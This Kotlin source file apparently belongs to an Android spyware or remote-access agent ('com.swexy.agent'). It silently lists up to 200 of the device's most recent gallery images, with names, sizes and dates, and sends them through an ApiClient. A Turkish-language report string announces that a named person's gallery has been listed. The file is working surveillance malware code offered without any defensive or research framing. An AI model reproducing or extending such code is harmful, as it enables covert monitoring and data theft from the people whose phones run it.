package com.swexy.agent

import android.content.Context
import android.provider.MediaStore
import org.json.JSONArray
import org.json.JSONObject

object GalleryCollector {
    fun collect(ctx: Context) {
        val arr = JSONArray()
        val uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI
        val projection = arrayOf(
            MediaStore.Images.Media._ID,
            MediaStore.Images.Media.DISPLAY_NAME,
            MediaStore.Images.Media.SIZE,
            MediaStore.Images.Media.DATE_ADDED
        )
        ctx.contentResolver.query(uri, projection, null, null, "${MediaStore.Images.Media.DATE_ADDED} DESC")?.use { c ->
            var count = 0
            while (c.moveToNext() && count < 200) {
                arr.put(JSONObject().apply {
                    put("id", c.getLong(0))
                    put("name", c.getString(1) ?: "")
                    put("size", c.getLong(2))
                    put("date", c.getLong(3))
                })
                count++
            }
        }
        ApiClient.send(ctx, JSONObject().apply {
            put("event", "galeri")
            put("images", arr)
            put("report", "🖼 <b>{name}</b> adlı kişinin galerisi listelendi (${arr.length()} görsel).")
        })
    }
}